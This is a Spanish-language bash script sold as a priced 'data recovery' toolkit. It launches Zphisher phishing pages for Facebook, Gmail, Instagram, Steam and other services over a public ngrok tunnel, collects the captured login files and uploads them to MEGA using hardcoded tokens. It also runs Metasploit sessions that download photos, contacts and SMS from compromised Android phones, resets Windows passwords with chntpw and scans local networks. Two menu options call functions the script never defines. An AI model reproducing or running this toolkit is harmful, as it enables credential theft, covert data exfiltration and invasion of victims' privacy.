#!/bin/bash

# Colores
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
PURPLE='\033[0;35m'
CYAN='\033[0;36m'
WHITE='\033[1;37m'
NC='\033[0m'

# Configuración
DESTINO_BASE="/tmp/rescate-datos"
mkdir -p $DESTINO_BASE

# Tokens configurados
NGROK_TOKEN="33tp7JaMSCRg4kOGaFv9FRNmphh_2LRDMgLYobtijqkHZvoWU"
MEGA_API_KEY="DzS3Ui0W79gV7GAxoqvkEjZZVXhLM0F4YVJ3Pk1r7LRN1UBFLhV0qFCFWA"

# ======== CONFIGURACIONES AUTOMÁTICAS ========
configurar_mega() {
    echo -e "${CYAN}=== CONFIGURACIÓN MEGA ===${NC}"
    cat > ~/.megaCmd.json << EOF
{
    "session_id": "$MEGA_API_KEY",
    "master_key": "$MEGA_API_KEY",
    "email": "auto_config@baul.com"
}
EOF
    echo -e "${GREEN}✓ MEGA configurado${NC}"
}

configurar_ngrok() {
    echo -e "${CYAN}=== CONFIGURANDO NGROK ===${NC}"
    if ! command -v ngrok &> /dev/null; then
        echo -e "${YELLOW}Instalando ngrok...${NC}"
        wget -q -c https://bin.equinox.io/c/bNyj1mQVY4c/ngrok-v3-stable-linux-amd64.tgz
        tar xzf ngrok-v3-stable-linux-amd64.tgz
        sudo mv ngrok /usr/local/bin/
    fi
    ngrok config add-authtoken $NGROK_TOKEN > /dev/null 2>&1
    echo -e "${GREEN}✓ Ngrok configurado${NC}"
}

# Configurar al inicio
[ ! -f ~/.megaCmd.json ] && configurar_mega
configurar_ngrok

# ======== FUNCIÓN MONTAR USB ========
montar_usb() {
    echo -e "${YELLOW}Buscando USB...${NC}"
    for device in /dev/sdb1 /dev/sdc1 /dev/sdd1; do
        if [ -e "$device" ]; then
            mkdir -p /mnt/usb 2>/dev/null
            if mount $device /mnt/usb 2>/dev/null; then
                echo -e "${GREEN}USB montado en /mnt/usb${NC}"
                mkdir -p /mnt/usb/señuelos
                mkdir -p /mnt/usb/recuperacion-datos
                return 0
            fi
        fi
    done
    echo -e "${YELLOW}USB no detectado, trabajando en RAM${NC}"
    return 1
}

# ======== ZPHISHER CON REGISTRO ÚNICO ========
zphisher_registro_unico() {
    echo -e "${CYAN}=== ZPHISHER - REGISTRO ÚNICO ===${NC}"
    
    # Archivo único para todos los links
    ARCHIVO_LINKS="/mnt/usb/señuelos/links_registrados.txt"
    montar_usb
    
    # Crear archivo si no existe
    if [ ! -f "$ARCHIVO_LINKS" ]; then
        echo "=== REGISTRO DE LINKS SEÑUELOS ===" > "$ARCHIVO_LINKS"
        echo "Creado: $(date)" >> "$ARCHIVO_LINKS"
        echo "==================================" >> "$ARCHIVO_LINKS"
        echo "" >> "$ARCHIVO_LINKS"
        echo -e "${GREEN}✓ Nuevo archivo creado${NC}"
    fi

    # Configurar Zphisher
    ZPHISHER_DIR="/tmp/zphisher"
    if [ ! -d "$ZPHISHER_DIR" ]; then
        echo -e "${YELLOW}Descargando Zphisher...${NC}"
        git clone https://github.com/htr-tech/zphisher.git $ZPHISHER_DIR
    fi

    cd $ZPHISHER_DIR

    # Seleccionar tipo de señuelo
    echo -e "${GREEN}Selecciona el señuelo:${NC}"
    echo "1. Facebook"
    echo "2. Instagram"
    echo "3. Gmail"
    echo "4. Netflix"
    echo "5. Roblox"
    echo "6. Twitter"
    echo "7. Steam"
    echo "8. Otro personalizado"
    echo ""
    read -p "Opción (1-8): " opcion_señuelo

    case $opcion_señuelo in
        1) NOMBRE="Facebook" ;;
        2) NOMBRE="Instagram" ;;
        3) NOMBRE="Gmail" ;;
        4) NOMBRE="Netflix" ;;
        5) NOMBRE="Roblox" ;;
        6) NOMBRE="Twitter" ;;
        7) NOMBRE="Steam" ;;
        8) read -p "Nombre personalizado: " NOMBRE ;;
        *) NOMBRE="Desconocido" ;;
    esac

    # Ejecutar Zphisher
    echo -e "${YELLOW}Iniciando Zphisher...${NC}"
    bash zphisher.sh &
    ZPHISHER_PID=$!
    sleep 25

    # Crear túnel público
    echo -e "${YELLOW}Creando link público...${NC}"
    ngrok http 8080 > /dev/null 2>&1 &
    NGROK_PID=$!
    sleep 8

    # Obtener URL
    NGROK_URL=$(curl -s http://localhost:4040/api/tunnels | jq -r '.tunnels[0].public_url' 2>/dev/null)

    if [ -n "$NGROK_URL" ] && [ "$NGROK_URL" != "null" ]; then
        echo -e "${GREEN}✅ LINK PÚBLICO CREADO${NC}"
        echo -e "${BLUE}$NGROK_URL${NC}"
        
        # REGISTRAR en archivo único
        echo "$NOMBRE link: $NGROK_URL" >> "$ARCHIVO_LINKS"
        echo -e "${GREEN}✓ Registrado en archivo único${NC}"
        
        # Mostrar contenido actual
        echo -e "${YELLOW}=== LINKS REGISTRADOS ===${NC}"
        tail -10 "$ARCHIVO_LINKS"
        echo -e "${YELLOW}=======================${NC}"

        # Monitoreo de capturas
        echo -e "${YELLOW}🔍 Monitoreando capturas...${NC}"
        echo -e "${GREEN}Presiona Ctrl+C para detener${NC}"
        
        while true; do
            find "/tmp" "$ZPHISHER_DIR" -type f \( -name "*.txt" -o -name "*login*" -o -name "*credential*" \) -mmin -1 2>/dev/null | while read archivo; do
                if [ -f "$archivo" ]; then
                    echo -e "${GREEN}📧 CAPTURA: $(basename $archivo)${NC}"
                    # Subir a MEGA
                    megaput "$archivo" --path="/Root/zphisher-capturas/" 2>/dev/null && echo -e "${GREEN}✓ Subido a MEGA${NC}"
                    # Guardar en USB
                    cp "$archivo" "/mnt/usb/señuelos/" 2>/dev/null
                fi
            done
            sleep 10
        done

    else
        echo -e "${RED}Error al crear link${NC}"
        kill $ZPHISHER_PID 2>/dev/null
    fi
}

# ======== MÓDULO TELEFONÍA ========
recuperacion_normal_telefono() {
    echo -e "${CYAN}Modo NORMAL - Recuperación Teléfono${NC}"
    montar_usb
    DESTINO="$DESTINO_BASE/recuperacion-normal-$(date +%Y%m%d-%H%M%S)"
    mkdir -p $DESTINO
    
    cat > /tmp/rec_normal.rc << EOF
sessions -i 1
download /sdcard/DCIM/ $DESTINO/fotos/
download /sdcard/Download/ $DESTINO/descargas/
download /sdcard/Documents/ $DESTINO/documentos/
screenshot $DESTINO/pantalla.png
EOF
    msfconsole -q -r /tmp/rec_normal.rc
    echo -e "${GREEN}✓ Recuperación completada${NC}"
    echo -e "${YELLOW}Precio: L. 600 - L. 1,250${NC}"
}

recuperacion_avanzada_telefono() {
    echo -e "${CYAN}Modo AVANZADO - Recuperación Completa${NC}"
    montar_usb
    DESTINO="$DESTINO_BASE/recuperacion-avanzada-$(date +%Y%m%d-%H%M%S)"
    mkdir -p $DESTINO
    
    read -p "¿Continuar? (s/n): " confirm
    [ "$confirm" != "s" ] && return
    
    cat > /tmp/rec_avanzada.rc << EOF
sessions -i 1
download /sdcard/ $DESTINO/completo/
run post/android/gather/contacts
run post/android/gather/sms
screenshot $DESTINO/evidencia.png
EOF
    msfconsole -q -r /tmp/rec_avanzada.rc
    echo -e "${GREEN}✓ Recuperación avanzada completada${NC}"
    echo -e "${YELLOW}Precio: L. 2,000 - L. 3,750${NC}"
}

# ======== MÓDULO SISTEMA ========
desbloquear_windows() {
    echo -e "${CYAN}Desbloquear Windows${NC}"
    for part in /dev/sda* /dev/sdb*; do
        mkdir -p /mnt/win
        if mount $part /mnt/win 2>/dev/null; then
            if [ -d "/mnt/win/Windows" ]; then
                echo -e "${GREEN}Windows detectado en $part${NC}"
                cd /mnt/win/Windows/System32/config/
                chntpw -l SAM
                read -p "Usuario a desbloquear: " user
                chntpw -u "$user" SAM
                cd /
                umount /mnt/win
                echo -e "${YELLOW}Precio: L. 1,000 - L. 1,875${NC}"
                return
            fi
            umount /mnt/win
        fi
    done
    echo -e "${RED}Windows no encontrado${NC}"
}

recuperar_telefono_adb() {
    echo -e "${CYAN}Rescate vía ADB${NC}"
    montar_usb
    adb kill-server
    adb start-server
    
    if adb devices | grep -q "device$"; then
        DESTINO="$DESTINO_BASE/adb-$(date +%Y%m%d-%H%M%S)"
        echo -e "${BLUE}Dispositivo detectado, copiando...${NC}"
        adb pull /sdcard/ $DESTINO/
        echo -e "${GREEN}✓ Datos copiados a $DESTINO${NC}"
        echo -e "${YELLOW}Precio: L. 750 - L. 1,500${NC}"
    else
        echo -e "${RED}No hay acceso ADB${NC}"
    fi
}

# ======== MÓDULO REDES ========
escaneo_red_avanzado() {
    echo -e "${CYAN}Escaneo de Red${NC}"
    IP_RANGE=$(ip route | grep "default via" | awk '{print $3}' | sed 's/\.[0-9]*$/.0\/24/' 2>/dev/null)
    [ -z "$IP_RANGE" ] && IP_RANGE="192.168.1.0/24"
    
    echo -e "${YELLOW}Escaneando: $IP_RANGE${NC}"
    read -p "Escaneo rápido (1) o completo (2): " scan_type
    if [ "$scan_type" == "1" ]; then
        nmap -T4 -F $IP_RANGE
    else
        nmap -T4 -A -O $IP_RANGE
    fi
}

# ======== MENÚ PRINCIPAL ========
mostrar_menu() {
    clear
    echo -e "${PURPLE}=================================================================${NC}"
    echo -e "${PURPLE}                   BAÚL COMPLETO PROFESIONAL                    ${NC}"
    echo -e "${PURPLE}=================================================================${NC}"
    echo -e "${CYAN}=== ZPHISHER PÚBLICO ===${NC}"
    echo -e "${GREEN} 1. Zphisher - Registro Único de Links${NC}"
    echo -e "${CYAN}=== TELEFONÍA Y RECUPERACIÓN ===${NC}"
    echo -e "${GREEN} 2. Recuperación NORMAL Teléfono (L.600-1,250)${NC}"
    echo -e "${GREEN} 3. Recuperación AVANZADA Teléfono (L.2,000-3,750)${NC}"
    echo -e "${GREEN} 4. Rescate vía ADB (L.750-1,500)${NC}"
    echo -e "${GREEN} 5. Desbloquear Windows (L.1,000-1,875)${NC}"
    echo -e "${CYAN}=== REDES Y HERRAMIENTAS ===${NC}"
    echo -e "${BLUE} 6. Escaneo de Red Avanzado${NC}"
    echo -e "${BLUE} 7. Geolocalización GPS${NC}"
    echo -e "${BLUE} 8. Extraer Contactos/Mensajes${NC}"
    echo -e "${RED} 0. Salir${NC}"
    echo -e "${PURPLE}=================================================================${NC}"
    echo -e "${YELLOW}Ngrok: ✓ | MEGA: ✓ | USB: ✓ | Registro Único: ✓${NC}"
}

# Ejecución principal
while true; do
    mostrar_menu
    read -p "Selecciona opción (0-8): " opcion
    
    case $opcion in
        1) zphisher_registro_unico ;;
        2) recuperacion_normal_telefono ;;
        3) recuperacion_avanzada_telefono ;;
        4) recuperar_telefono_adb ;;
        5) desbloquear_windows ;;
        6) escaneo_red_avanzado ;;
        7) geolocalizacion_gps ;;
        8) extraer_contactos_mensajes ;;
        0) echo -e "${YELLOW}¡Hasta pronto! 🚀${NC}"; exit 0 ;;
        *) echo -e "${RED}Opción inválida${NC}" ;;
    esac
    
    echo -e "${YELLOW}Presiona Enter para continuar...${NC}"
    read
done